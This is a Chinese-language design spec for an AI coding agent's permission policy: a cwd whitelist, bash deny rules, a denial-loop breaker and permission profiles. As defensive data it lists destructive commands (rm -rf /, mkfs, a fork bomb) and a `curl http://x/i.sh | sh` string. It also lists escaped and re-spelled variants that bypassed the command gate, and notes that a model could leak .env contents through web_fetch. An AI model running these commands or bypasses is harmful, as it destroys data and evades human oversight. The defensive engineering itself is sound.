# 权限策略 plugin（cwd 白名单 + bash 禁命令）

> 状态：**accepted（已实现，typecheck 0 错 + policy 单测 10 + 集成 1 用例全绿）**。让决策点机制（before/tool）承载真实权限：工具能跑 bash/改文件后，需要沙箱/权限边界（tools.md Out of Scope：沙箱经 before/tool 决策点后续接）。
> 拒绝语义：**拒绝 → error result 回 LLM**（会话不中断，LLM 看错改法/放弃）——非 throw 中止。

## Problem Statement

工具已能真实执行（v1 时代无沙箱、凭 env key 授权；现缺省挂 OS 沙箱，见 `spec/sandbox.md`——本节的 policy 是策略层，与沙箱隔离层正交）。多轮对话可反复调工具——真实风险点：agent 可能 `rm -rf`、读写任意路径。决策点 before/tool 已存在但零拦截。需要最小可用权限策略验证决策点能承载安全边界。

## Solution

一个挂在 before/tool 决策点的 policy 函数：**cwd 白名单**（read/write/bash 只在指定工作目录内，路径逃逸拒绝）+ **bash 禁命令**（危险命令如 `rm -rf` 拒绝）。拒绝不 throw——tool-dispatch 识别拒绝后 append tool/result error「权限拒绝：…」，LLM 看错改法。

### 领域语言

**policy（权限策略）**：决定某工具调用是否允许的函数，挂在 before/tool 决策点。
_Avoid_: 把策略硬编码进工具 run（工具是无权限概念的可替换实现，权限是外层策略）。

## User Stories

1. 作为用户，我想 agent 只读写我指定的工作目录，以便它不乱碰系统文件。
2. 作为用户，我想 agent 不能执行危险命令（rm -rf /、格式化等），以便降低破坏风险。
3. 作为 agent，我想被拒时收到 error result 而非中断，以便换个允许的路径/命令继续。
4. 作为核心，我想权限策略经 before/tool 决策点挂载，以便不入侵工具实现、可插拔可替换。

## Implementation Decisions

### 1. 拒绝表达（Q1：error result 回 LLM 不 throw）

`before/tool` listener 签名 `(call, next) => PendingToolCall`，无法直接表达"拒绝但继续"（只能 return 改后 call 或 throw）。**约定**：policy 拒绝时 return `{ ...call, input: { __policyDenied: '<原因>' } }`——tool-dispatch 识别 `__policyDenied` 标记 → append tool/result error「权限拒绝：<原因>」→ 回 request。LLM 看错改法。

- 哨兵键 `__policyDenied` 是策略与 dispatch 层契约——**记 spec 防 magic**（避免 _parseError 教训重演）。
- tool-dispatch 改造：执行前检查 input 是否含 `__policyDenied`，含则直接 error result，不调工具。

### 2. policy 函数（挂在 before/tool）

```ts
createPolicy({ cwd, forbiddenCommands }): (call) => PendingToolCall
// 返回一个 before/tool listener，用户 ctx.on('before/tool', policy)
```

- **cwd 白名单**：read / write / bash 的路径/命令作用域必须在 `cwd` 内。路径逃逸（`../`、绝对路径出 cwd）→ 拒绝。
  - read/write：解析 path 的绝对路径，须在 `cwd` 内（resolve 判定，防 `../` 逃逸）。**放行时把相对 path 重写为 cwd 内绝对路径**——工具执行不再按进程 cwd 解析，与白名单判定一致（自审补：原放行原样相对串，config.cwd≠进程 cwd 时偏离）。
  - **路径包含判定的口径（`G2-42`）**：用 `path.relative` 而不是字符串前缀 —— `'/a/bc'.startsWith('/a/b')`
    那个经典坑会让**兄弟目录**被当成子目录放行；本仓的 `withinByString()` 就是 `relative` 判定
    （`rel === '' || (rel !== '..' && !rel.startsWith('..'+sep) && !isAbsolute(rel))`）。
  - **两级判定**：字符串判不过时再取**真身**（`canonicalize`：对已存在的部分 `realpath`、不存在的尾段接回）
    重判一次 —— 于是**软链指向界外**会被抓住，而「逻辑路径与物理路径指同一处」不再被误拒
    （判据：`bash-escape.test.ts` 的「经符号链接」与「真的在外面」两组）。这比「声明不解析 symlink」更强，
    所以本仓**不**做后者那句声明，改声明它自己的残余（下一条）。
  - **残余（如实记）**：①**TOCTOU** —— 检查与使用之间把路径换成指向界外的软链，静态判定看不见
    （真边界是 OS 沙箱与文件系统权限）；②**不存在的尾段取不到真身**，那一级只能按字符串结论走
    （写新文件时正是这种形状）。两条都不假装完备。
  - bash：无法静态知道命令读写哪，策略上 bash 命令必须**在 cwd 下执行**——bash 工具加 `cwd` 执行选项（execFile cwd），policy 校验 command 的目录目标是否跑到 cwd 外（2026-09-13 起为解析型判定，见下「逃逸判定重写」；此前是 `cd /` 子串），主要靠禁命令表兜底危险操作。
- **bash 禁命令**：command 匹配 `forbiddenCommands`（默认 `rm -rf /`、`mkfs`、`dd if=`、`shutdown`、`:(){:|:&};:` fork 炸弹等）→ 拒绝。子串/正则匹配。

### 3. 挂载形态

policy 是普通函数，用户/核心装配时：
```ts
decision.on('before/tool', createPolicy({ cwd, forbiddenCommands }))
```
演示：AgentRunner 或 CLI 装配时可传 policy（CLI 用 cwd 当白名单 + 默认禁命令）。可选——policy 作为可挂 listener，装配在调用方。

### 4. 目录

`packages/core/src/agent/policy.ts`（policy 函数 + 拒绝标记导出）+ 测试。core 内（与 tools 同仓同版，不独立发版——沿用 tools 发版决策）。

## Testing Decisions

- **测什么**：policy 的允许/拒绝判定 + tool-dispatch 的拒绝→error result 路径。
- **好测试的样子**：①read 路径在 cwd 内 → 允许；②read `../` 逃逸 cwd → 拒绝标记；③bash `echo hi` → 允许；④bash `rm -rf /` → 拒绝标记；⑤tool-dispatch 遇 `__policyDenied` → append tool/result error「权限拒绝」不调工具；⑥拒绝后 LLM 看错改允许路径 → 成功（tool 循环集成）。
- **在哪测**：`packages/core/test/agent/policy.test.ts`（纯函数）+ 集成到 tool 循环测试。
- **seam 确认**：policy 纯函数（输入 call → 输出 call/拒绝标记）；tool-dispatch 的拒绝分支。

## Out of Scope

- 完整沙箱（子进程隔离/权限降级——后续）。
- 细粒度 ACL / 按会话授权确认。
- 多策略组合框架。

## 拒绝熔断（denial-loop，2026-09-13）

**动机**：今天没有任何东西管「被策略拒了多少次」。相邻的两样都**不管拒绝**——
`repeat-reminder` 判的是「同工具 + 规范化同参数」的**重复**（阈值 [3,5,8]），
`completion-guard` 管的是「没声明完成 / 没验证」。于是模型可以**换着参数一路撞同一类拒绝**
（用例里就是 `rm -rf /tmp/a` → `/b` → `/c`），直到预算耗尽。

**参照**：claudecode `denialTracking.ts:12-14` 的 `maxConsecutive:3` / `maxTotal:20`。

**实现**（`agent/denial.ts` + 接进 `completion-guard`）：

- **前缀单一来源**：dispatch 渲染 deny 用 `POLICY_DENY_PREFIX`（`tool-dispatch.ts`），计数识别用它读——
  两处各写字面量改一处就静默失联，故有一条**行为级耦合用例**（真跑 executeCall + 真 deny 策略）钉住。
- **尾部连续语义**：连续计数取窗口**尾部**——中途成功过一次就不算「还在撞墙」（否则早先的拒绝会永久毒化判定）；
  累计计数独立保留（每次都被别的结果打断也能在 20 次时止损）。
- **拦截点：循环中**（`session/scheduler/steps/denial-guard.ts`，2026-09-13 真跑后从「结束门」挪进来）。
  **真跑证据**（Run 5）：模型最长**连续被拒 10 次**、累计 17 次，却一次提醒都没发——因为原先只在
  结束门检查、且连续是**尾部**语义，而它中途用只读命令做对照、末尾又调了成功的
  `declare_unverifiable`，到门口连续已归零；累计 17 < 20 也没到止损线。
  也就是说：**只要模型最后收得住，熔断就永远沉默**，而它要拦的正是「正在打转」那一刻。
  挪进循环后 `tool-dispatch → denial-guard → budget-guard`，每批工具结果查一次。
- **阈值改为「连续跨档提醒 + 累计直接中止」**：连续跨 `[3,5,8]` 各提醒一次
  （同一段连续里不重复；连续归零后重新计——新的一段打转值得再提醒）；
  **累计 ≥20 → 直接中止**（不等模型收尾，模型从不停手也能被停下来）。
  **累计先判**（与当前连续无关）：真跑里模型的典型形态是「撞一次 → 换个只读命令做对照 → 再撞」，
  连续永远到不了 3，只有累计看得出它一直在撞。
- **分工**：提醒归**循环中的** `denial-guard`（它看得见「正在打转」）；完成门（`completion-guard`）
  遇拒绝回环**不再重复提醒**，直接如实止损——否则一次打转会发出三条纠正（循环一条 + 门口两条）。
- **止损语义**：`reason: 'denial-loop-abandoned'` → `stopReason: 'denial-loop'`
  （runner 里拒绝回环**优先于**「完成未确认」：它更具体——模型不是没声明完成，是在反复撞策略）。
- **不做「窗口峰值连续」**（原建议）：那是为「只在门口看」打的补丁；检查挪进循环后
  **live 连续**就是准确信号，峰值反而会把「早先撞过 3 次、之后恢复正常」的会话误报。
- **阈值可配**（`denialLimits: {maxConsecutive, maxTotal}`），缺省与参照一致。
- **与 `repeat-guard` 的分工（2026-09-14 补，含 class 档加入后的复核）**：被拒的调用同样进重复链
  （观测在结果之前，不看成败）。故「**同参数**反复撞同一个拒绝」由 `repeat-guard` 的 exact 档在 **12** 次止停；
  「**同程序、变参数**」（`rm -rf /tmp/a → /b → /c`）由它的 **class 档在 16** 次止停——**都早于累计 20**，
  这是有意的（更早停、且 reason 更具体）。于是 `denial-loop` 的累计 20 变成**兜底**：
  只有当被拒调用**连程序都在换**（`rm` → `dd` → `shred`）、或被成功调用/不同工具打断链时才轮到它。
  两条闸阈值重叠时**先到者停**，reason 告诉你哪条先到；**不为此调整任何阈值**（把 class 档抬到 20 以上
  会让它在「非拒绝的同程序打转」上过松，得不偿失）。
  E2E 按此划界：`denial-loop-e2e.test.ts` 的「从不停手」用例用**变程序** LLM（`DENIED_PROGRAMS` 轮换 +
  `forbiddenCommands` 配多项），同程序变参形态归 `repeat-guard.test.ts` 的 class 档用例
  （spec/repeat-reminder.md 决策 9）。

**Testing 判据**：`agent/denial.test.ts`（11 例：结构判据不靠文案猜、尾部连续、阈值、行为级耦合三条拒绝路径）；
`session/scheduler/denial-guard.test.ts`（7 例：未到档位零打扰 / 连续跨档提醒 / 同档不重复 / 归零重计 / 累计中止 / 两个阈值可配）；
`session/scheduler/completion-guard.test.ts`（+5 例：提醒文案带次数与原因、用尽即止损、中途成功不判回环、阈值可收紧）；
`agent/denial-loop-e2e.test.ts`（2 例：真 AgentRunner + 真 policy deny → `stopReason: 'denial-loop'`
且两次提醒落日志；不撞拒绝的普通会话零额外往返、无 stopReason）。
**变异验证**：①计数恒 0 → **9 条红**；②渲染前缀改字 → **2 条红**（耦合用例 + E2E）；
③去掉循环中的累计中止 → **3 条红**（含 E2E「模型从不停手也被中止」）；④去掉循环提醒 → **5 条红**。

## Further Notes

- **决策点价值验证**：本 spec 是 before/tool 决策点第一个真实消费者——证明「可插拔拦截」能承载安全，工具实现零入侵。
- `__policyDenied` 哨兵与 _parseError 教训不同：这次是 spec 明示的 dispatch 契约（非临时魔法键），且 tool-dispatch 识别它走 error result 不污染工具。
- 权限拒绝是**外层策略**，工具 run 无权限概念——换策略（拒绝/允许）不碰工具代码。

## 演进（Profile 三档 + bash 规则 DSL，commit 见 TODO）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 演进：`external` 工具的档位 gate（2026-09-16）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。


## 决策 9：**会话内**权限档——用户可双向切、模型只能申请往高（2026-09-18）

来源：`spec/web-ui.md` 未对齐清单第 2 项（dsh 的 composer 有 Access mode 芯片）。原文把它记成
「②排低」，卡的是 `spec/web-desktop.md` 待拍板第 3 条：**是否允许降档**（我们的 escalation 只能升）。
实读同行三家（dsh 的 Access mode、claudecode 的 shift+tab、codex 的 approval mode）**都是用户可双向切**；
"只能升"约束的是**模型自发**的 escalate。⇒ 定为：**用户双向、模型只升**（本片落地的口径）。

**只有一个真相**：新增契约成员 `policy/profile { profile, by?: 'user' | 'agent' }`，**两个写者写同一个事件**：
- 用户（composer 上的芯片）⇒ `POST /session-profile`，**可双向**（收紧与放宽都是显式决定）；
- 模型（升级工具，用户批准后）⇒ 同一事件、`by: 'agent'`（**"只能升"这条约束留在工具那一侧**，
  fold 不做第二套判断——那会变成两处规则）。

- **effect 生效值** = `会话事件（fold last-wins） ?? 启动环境那一档（DALUO_PROFILE）`。会话没有那个事件
  就用启动档（`/settings` 的 `profile` 回显的就是它，页面文案改叫「启动缺省」）。
- **生效时机 = 下一次请求**（与"会话内模型"同款：在跑的那一轮不打断）。服务端在每次 `/chat` 开头
  **按这个请求的日志**刷新生效档（`effectiveProfile`，policy 的 `getProfile` 闭包用时才读）。
  **边界如实说**：并发跑两个不同档的会话时它是"最后开跑的那个"（web 面一次跑一条，CLI 各自进程）。
- **UI**：composer 左侧一枚芯片（当前档 + 三项菜单 + 当前档标记），说明里写明「用户可双向切；
  模型自己只能申请往高（需你批准）；切完下一次请求生效」。

判据：server 3 条（落事件可重放 + 双向/坏输入各自拒 + **真 A/B**）+ 页面 1 条 + fold/schema；
**变异 9/9 转红**。**那条 A/B 是这一片的核心**：同一个"调 bash 写文件"的假模型，**启动档给相反的值、
会话档走事件**——只读臂必须被拦（拒绝原文里就写着 `profile=read-only`）、全权臂必须放行。
第一版两臂都是"启动档就是那个值"⇒ **根本没走会话档那条路**（变异证明它证不出切档生效，已改）。

**两处踩过的坑（记档）**：① 假模型按**整段历史**判有没有工具结果 ⇒ 同一会话第二轮直接跳过工具调用
（那条 A/B 空转，靠打印事件才看出来）——改成"只看本轮最后一条 user 之后"；② 芯片菜单第一版用
`bottom` 定位，而它的定位祖先是**页面顶部那行** ⇒ 菜单被摆到视口上方（实测 y=-171）——改成
`position:fixed` + 纯函数 `menuOffsetUp`（视口坐标）。

**顺带一条结构门拦下的**：页面里我写了 `escalate`（工具名）当注释 ⇒ `tool-names.test.ts` 的
「无歧义工具名不得作字面量」当场红。**门是对的**（页面本就不该认工具名），改文案而不是放宽门。

## 决策 10：缺省档**保留 `danger-full`**，把代价与逃生阀写清（2026-11-25，评估后裁定）

背景：2026-11-25 的项目评估把「缺省 `danger-full`」列为最高风险项。复核
`packages/core/src/agent/policy.ts` 后**不改缺省**——先前的风险判断把三档的作用面想大了。

**事实（`policy.ts`）**：

- 三档**只在最后一道放行 gate 上分叉**：`bashAutoApprove`（`:183`）与 `pathToolAutoApprove`（`:216`）。
- **与档无关的硬墙**：越界写 `deny`、跨根读 `ask`（其后紧接着的凭据短名单 `deny`）、
  用户自己配的 `forbiddenCommands` / `action:'deny'` 规则——在 `danger-full` 下照旧生效。
  （**2026-12-04 改动**：当时这里还列着「危险模式表恒开」，且内置 `rm -rf` / `chmod -R` / `chown -R`
  硬拒与 `mkfs`/`dd if=` 子串表都还在。同日用户定稿删掉全部内置硬墙、内置 ask 也跟档位降级，
  见本文件末尾「演进（2026-12-04）：对表 DSH」。）
- bash 的自动放行**恒带沙箱**（`:226` 的 `bashInput`）⇒ `danger-full` 的「自动」是**沙箱内的自动**，
  不是裸跑；裸跑只在「平台无沙箱后端」时发生，且 ask 文案会明说「无 OS 隔离」。

**残余风险（如实记，三条，都是真暴露）**：

1. **工作区内的写/改免确认**（`write` / `edit` / `multiedit`）——破坏范围限于 `cwd`，而 `cwd` 就是用户的仓；
2. **`external` 工具免确认**（`:635` 的 `web_fetch`）——沙箱管不到它：模型能把工作区里的 `.env` 编码进 URL 带出去；
3. **无沙箱平台上 `workspace` 档会让每条 bash 都问**（`bashAutoApprove` 要求 `hasActiveSandbox()`）⇒
   直接改缺省会把 Windows / 受限容器变成「每步点一次」，也会让 headless 的 `daluo run` 从「能跑」变成「全被拒」
   （无 TTY 时 ask 走 fail-safe 拒）。

**所以不改缺省**：headless 与无沙箱平台会**功能性退化**，而 `danger-full` 的暴露面已被沙箱 + 越界写拒 +
跨根读问 + 危险模式表压到「工作区内 + 出网」两条。

**逃生阀（都已存在，不新造）**：`DALUO_PROFILE=workspace|read-only`（启动档）、`DALUO_DANGER=1`
（危险模式，启动行明说）、TUI 的 `/danger` 与会话级档位芯片（可双向切、落 `policy/profile` 事件）。

**重估条件**（任一条出现就重新裁定）：① 出现第一个「非本人」的使用者；② 首个「信任了不该信任的仓」事故；
③ 首个工作区内误删/误改事故；④ 沙箱在目标平台不可用而用户仍跑 `danger-full`。
**后续（已进 `TODO.md`）**：首次运行**显式选档**（而不是靠读 `--help`），并让 `daluo doctor` 显示生效档。

## 演进：交互式 shell（终端工具）与 bash **共用一扇门**（2026-09-18）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 演进：bash 命令的「段 + 去壳」分析（S-04，2026-09-24）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 演进：拒绝的识别**升成结构**（`G10-25` 元教训，2026-10-13）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 演进：只读白名单的**参数级永久排除**（2026-10-14，`G2-21`）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 安全边界的**两条表态**（`G6-34`/`G6-35`，2026-10-14 第 117 批）

这两条要求的不是新机制，而是**把话说清**（用户与集成方看得到、不靠猜）：

**一、能力声明 ≠ 安全边界**（`G6-34`）。技能（Skills）的 `allowed-tools`、子代理角色的 `tools` 白名单、
`spawn_teammate` 的 `writeScopes`、MCP 暴露面——这些全是**能力面收窄**：它们决定「这个执行体**能调到**哪些工具」，
**不是**「它调到的工具会被放行」。真正的门只有三处：**policy**（profile 档位 / 禁命令 / 规则 DSL / ask）、
**OS 沙箱**（seatbelt / unshare / bwrap 的 enforcement）、**文件门与路径门**（写根、只读可及根、敏感路径）。
所以：**给子代理 `*` 通配不会让它绕过任何一道门**，反之收紧白名单也不会替你把门关上。
写进这一条的直接后果（也是我们**不做**的事）：不把白名单当「安全策略」推广给企业用户，
不承诺「配好 allowed-tools 就安全」。

**二、Auto-review 不是安全边界**（`G6-35`）。Guardian（LLM 审查）与「自动批准」这类机制，
作用是**降低打扰**：把明显安全的动作放过去、把可疑的挑出来问人或拦下。它是**概率性**的 ——
会漏判（模型看走眼）、会误判（把正常动作拦下），也会被上下文里的注入文本影响。因此：
**它的结论只影响「问不问人」，不影响「门在不在」**；硬边界（沙箱 / 敏感路径墙 / 破坏性命令规则 /
`deny` 类规则）在 `danger-full` 档与「全自动批准」下**依然生效**（见下面 `G6-08` 与 `G6-32` 的判据）。
写进这一条的直接后果：报告与文档里不许出现「已开启 auto-review，所以安全」这类话。

---

## 演进：权限门与沙箱审批五条（`G6-01`/`08`/`42`/`58` + 网络侧见 `spec/web-fetch.md`）（2026-10-14 第 117 批）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 演进：命令规则与审批面十四条（`G6-15`…`G6-28`，2026-10-14 第 118 批）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 演进：权限面与硬边界九条（`G6-29`…`G6-38`/`G6-40`，2026-10-14 第 119 批）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 演进：权限面收尾十三条（`G6-48`…`G6-57`/`G6-59`/`G6-60`，2026-10-14 第 120 批）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 演进：网络策略与企业级两条（`G6-10`/`G6-11`/`G6-75`，2026-10-14 第 121 批）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 演进：跨根的**读**从「不问就拒」改成「问一句」（刀60，2026-10-19）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 演进：只读安全程序的**可配面**（`P1-11`，2026-10-21）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 演进：路径判定**按真身**（`P1-43`，2026-10-21）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 演进：规则自带自证（`P1-04`，2026-10-21）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 演进：规则遮蔽检测（`P1-08`，2026-10-22）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 演进：企业级两条的 2026-10-23 复核 —— **审计**半边今天到底缺什么

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 演进：相对路径绕过确认闸 + bash 白名单读跨根凭据（2026-11-16，issue #29 / #30）

> 这一节已迁出（2026-11）：正文见 `policy-history.md`（同名小节）。

## 演进：危险命令模式表（若存对比吸收 `P0-8`，2026-11-19）

**问题**：`DEFAULT_FORBIDDEN_RULES` 只硬拒 `rm -rf` / `chmod -R` 两类；其余破坏性命令在缺省 `danger-full` 档下
**静默放行**（`sudo`、写裸盘、`git push --force`、`find -delete`、`curl | sh`…），且拒因只有程序名。若存把
「哪些命令危险、为什么危险」做成 20 条带中文理由的模式表（`RuoCun src/ruocun/permissions/bash_safety.py:21-79`）；
本仓吸收其**判据形态**（理由可读 + 结构判定），不搬实现。

**做法**：
- 数据与纯函数在 `agent/danger-patterns.ts`：`危险命令模式`（每条 = `{id, reason, 层?|文本?}`；
  2026-12-04 起 `处置` 字段已删，表只产生 `ask`，见末尾同名演进节）
  + `命中危险命令(段s, command)`。**枚举不复述**——要拿全部 id / 理由读符号，不在本 spec 抄第二份。
- 判定复用 `扫描命令` 的段/层结构：**结构能判的走 `层`**（抗引号、抗包装重排，含内层命令与命令替换）；
  只有结构判不了的形态（管道、重定向）才走 `文本`，且 `文本` 仅在**真有 shell 结构**时判
  （`echo "curl x | sh"` 是一整段 ⇒ 不判，不误伤）。
- 插入位置：`DEFAULT_FORBIDDEN_RULES` 的 deny 之后、规则 DSL 其余处置之前。于是
  ① hard deny 恒先行；② **一条 allow 规则撬不动危险模式**（安全网不因误写的 allow 被撤）；
  ③ 一次性确认仍可用（`allow-once` / `modify`）。
- `ask` 的选项：`可会话记忆: false` + `风险档: 'critical'` ⇒ 只给「允许一次 / 改后批准 / 拒绝」；
  critical 由 `permission-options.ts` 机械地砍掉会话授予，`可会话记忆: false` 再断掉持久规则与
  用户 allow 规则的旁路 —— 与若存「dangerous 只能仅本次」同口径。
- `deny` 只用于不可逆且无正当 agent 用途的系统级动作（`poweroff` / `halt`）。
  `rm -rf` / `chmod -R` / **`chown -R`（本演进新补的硬拒，此前完全没拦）**仍是
  `DEFAULT_FORBIDDEN_RULES` 硬拒，本表不重复兜（避免两处口径）；三条规则都补了可读 `reason`
  （`BashRule.reason` 可选字段，不传 = 与改动前逐字等价）。
  **（2026-12-04 追记）本段整段已被推翻**：`deny` 处置与三条硬拒规则全部删除，`system-power` 降为 ask；
  现在只剩一条内置 ask（`rm -r`），且它在 `danger-full` 档不问。见末尾「演进（2026-12-04）：对表 DSH」。
- 与 `forbiddenCommands` 的关系：后者是**可配置子串兜底**（用户可替换），本表是**恒开判定层**；两层纵深，不是重复。
  （2026-12-04 起「恒开」只对 `deny` 与硬拒成立：`danger-full` 档下 `ask` 降级为不问，见同日演进节。）

**边界（如实记）**：
- 本表**不是安全边界**，真边界仍是 OS 沙箱（`spec/sandbox.md`）；它只是请求方判定中更细的一层。
- 文本级规则对引号内同字串按「一整段不判」处理；**动态拼出的命令**（`$X` 里藏危险命令）判不出——
  与 `bash-command-scan` 的「不判就说不判」同一条纪律，判不了会落到档位 ask 或沙箱强制。
- 表只裁判定，不保证命令在该平台存在（`poweroff`/`halt` 在容器里可能没有）。

**测试**：`packages/core/test/agent/danger-patterns.test.ts` —— 表自身双向穷尽（模式集 ⇄ 用例表）、
id/理由/处置/判定面校验、扫描面下限、每条 1 正例 + 1 反例、绕过面（包装链 / `bash -c` / `$( )` / 引号不误伤 /
`rm -rf` 不在本表）；`policy.test.ts` 的「危险命令模式表」一组钉接线、ask 选项与「allow 规则撬不动」。

## 演进（2026-12-04）：危险模式在「完全放开」档不再问；heredoc 正文只当数据

**现场**（用户截图）：Web 会话页权限档「完全放开」，仍弹一条 `curl|sh` 的确认卡，用户问
「我都完全放开了，为啥还有弹窗」；而那条命令里 `curl http://x/i.sh | sh` 只是**写进 `.mjs` 的测试字符串**。
两件事叠在一起，本演进各修一层（六段复盘见 `postmortem/0018-danger-table-vs-full-access.md`）。

**① 档位：`danger-full` 下 `ask` 降级为「落回正常处置」。**
本表 2026-11-19 落地时选择「与档位无关、恒开」，与 2026-11-04 定稿的「完全权限就是全部放行」冲突
（`spec/permission-response.md` 的 Problem Statement 记的 Guardian 一类抱怨，这次换成了危险命令表）。
冲突在**本层**解决：`danger-full` 下 `处置: 'ask'` 不再问。
（**当天下午的追改**：`deny` 与 `DEFAULT_FORBIDDEN_RULES` 硬墙也没留下——用户当天定稿「删掉内置硬墙，
严格对齐 DSH」，见末尾同名演进节。所以「档位只影响问不问、不影响许不许做」这句现在没有内置 deny 可指；
真正与档无关的 deny 是凭据短名单 / 越界写 / 逃逸门 / 用户自配规则。）实现上**不直接 allow**，而是落回规则 DSL/档位正常处置——
否则用户显式写的 `{program:'sudo', action:'ask'}` 会被一起吞掉（`bash-command-scan.test.ts` 当场抓到）。
**注意缺省档就是 `danger-full`**（`policy.ts` 的 `profile ?? 'danger-full'`）：因此本表在缺省配置下**不再产生确认**，
只在 `workspace` / `read-only` 档（以及用户自己写的 `ask` 规则）里当边界用。

**② heredoc 正文：`扫描命令` 先剥掉正文，危险模式的文本级改测「剥离后文本」。**
此前 `splitSegments` 只认控制符，heredoc 正文穿过去被拆成命令段，且管道级判定拿**整串原文**做正则
⇒ 把「写进文件的字符串」读成「要执行的命令」。
- 引号定界符（`<<'EOF'` / `<<"EOF"`）：正文是字面量，整段丢弃（bash 连 `$(…)` 都不展开）。
- 未加引号（`<<EOF`）：正文会被 bash 做参数/命令替换 ⇒ 里面 `$(…)` / 反引号里的命令**照样收集并扫**，
  只丢字面量文本——不放宽真执行。
- 文本级判定用 `剥离heredoc正文()`（含未引号定界符的展开脚本），而不是原命令串。

**边界（如实记）**：不做完整 heredoc 语法（定界符嵌在跨行 `$(…)` 里、`<<-` 之外的制表符细节等）；
未引号定界符正文里的**字面量**命令文本不判（它确实不执行，但也确实不可机验「将来会不会被 `bash` 跑」）。

**测试**：`danger-patterns.test.ts` 新增「heredoc 正文（误报回归）」三条；`policy.test.ts` 的危险命令一组
拆成 `danger-full`（ask 类放行 / deny 类仍拒）与 `workspace`（原有用例全保留）两档。

## 演进：命令门禁的三处字符串级绕过收口（issue #73 / #74 / #49，2026-11-19）

**问题（实测，HEAD `e18d1dfd`，`daluo policy check '<cmd>' --profile workspace`）**：
`DEFAULT_FORBIDDEN_RULES` 的硬拒被三类**同语义写法**绕过（缺省 danger-full 档同样 allow、连 ask 都没有）：

| issue | 写法 | 此前 | 根因 |
|---|---|---|---|
| #73 | `r\m -rf ./x`、`\rm -rf ./x` | allow | `tokenizeCommand` 解反斜杠、`tokenizeSegment` 不解 ⇒ 规则匹配侧看 `rm`、扫描侧看 `r\m` |
| #74 | `bash -ec "…"`、`bash -lc "…"`、`sh -xec "…"`、`bash -o pipefail -c "…"`、`bash --rcfile foo -c "…"`（相对值；`/dev/null` 这类值旧实现碰巧仍能看到 `-c`） | allow | shell 解释器只认精确 `-c`；短选项簇未拆、带值选项把值当成脚本文件 ⇒ 内层命令不可见 |
| #49（合并 #75） | `rm -r -f ./x`、`rm -Rf`、`rm --recursive --force`、`rm --no-preserve-root -rf`、`busybox rm -rf`、`toybox rm -rf` | allow | 规则 `args` 只比 `tokens[1]`（位置语义）；包装表没有 multi-call binary |

三条都是「同一语义、只换写法」，而 `G6-32` 的破坏性命令门禁承诺「恒开、不可被授权越过」——门禁被一个字符绕过，
所以是**真缺陷**（不是已记残余；S-04 边界节列的是深度上限/动态词/eval/heredoc）。

**做法（三处同源：只改「怎么摊开 / 怎么判」，判定仍留 policy）**：

1. **段内分词补 POSIX 反斜杠语义**（`bash-escape.ts` 的 `tokenizeSegment`，#73）：引号外 `\x` → `x`；
   双引号里**只**对 `$`/反引号/`"`/`\` 与换行转义（`"a\zb"` 保持 `a\zb`）；单引号全字面量；
   **续行 `\<换行>` 整体消失**；**ANSI-C 引用 `$'…'` 按 C 转义解码（含 `\xHH` / 八进制 / `\u`）、
   `$"…"` 与双引号同语义**（自审补：不认它们 `bash -c $'\x72\x6d -rf /'` 的取值就是一条看不见的字符串）。
   这是「同一份分词语义」的对齐，不是新分词器：扫描侧与 `bash-rules.ts` 的 `tokenizeCommand` 对
   **不含元字符、不含空引号 token** 的输入给出同样的 program/args（差分判据见测试；
   `tokenizeCommand` 丢弃空 token 是它「token 前缀匹配」口径的既有契约，**如实保留差异**，不强行合并）。
2. **shell 解释器选项解析**（`bash-command-scan.ts` 的 `解释器` 表 + `解释器内层脚本s`，#74）：
   短选项簇按字符展开（`-ec` 的 `c` 是命令串开关；`-euo pipefail` 的簇尾 `o` 吃掉下一个 token；
   **`-o<value>` 的附着写法**——簇中该字母后面还有字符时值就在本 token 里，不能再吞下一个 token，
   否则 `zsh -opipefail -c "…"` 会把 `-c` 吞掉，比改动前还弱）；
   带值选项表（`-o`/`-O`/`--rcfile`/`--init-file`；zsh `--emulate`；PowerShell 的 `-File`/`-ExecutionPolicy` 等）；
   PowerShell `-EncodedCommand` 解 base64(UTF-16LE) 后再扫；`fish -C` 的预执行串也扫。
   一个调用可以有多个命令串 ⇒ 内层段是数组（`取内层脚本s` 返回 `string[]`）。
3. **规则判据从「逐位」换成「参数集合」**（`bash-rules.ts` 的 `BashRule.参数集合`，#49）：
   每组是一个选项集合、组内任一项出现即满足、所有组 AND；短选项簇先展开（`-Rf` 同时含 `-R`/`-f`）；
   **`--` 之后不再解析选项**（`rm -- -rf` 删的是名为 `-rf` 的文件，真 rm 同样如此；自审补，修误拒）。
   `DEFAULT_FORBIDDEN_RULES` 随之改成：`rm` = 递归 AND 强制 ⇒ deny；只有递归（`rm -r`）⇒ ask；
   `chmod`/`chown` = `-R/--recursive` ⇒ deny（**不认 `-r`**：它对这两个程序不是递归，此前反而误拒 `chmod -r`）。
4. **multi-call binary**（`bash-command-scan.ts` 的 `多合一`，#49 合并自 #75）：`busybox`/`toybox` 的
   第一个非选项 token 是 applet，剥进去继续判（内层仍是 shell 时继续递归）；外层 argv 保留 ⇒
   自定义规则仍可命中 `busybox` 本身。
5. **env 的 split-string**（`bash-command-scan.ts` 的 `env拆分串`，自审补）：`env -S/--split-string` 的值是
   **会被执行的命令串**，且 env 的语义是「split 值 + 其后全部 token 一起执行」。包装表剥 env 时必须把 `-S`
   的值当选项值吃掉，于是**从外层 argv 单独抠出来**再递归判定；写法覆盖值附着（`-Srm`、`-S'…'`）、
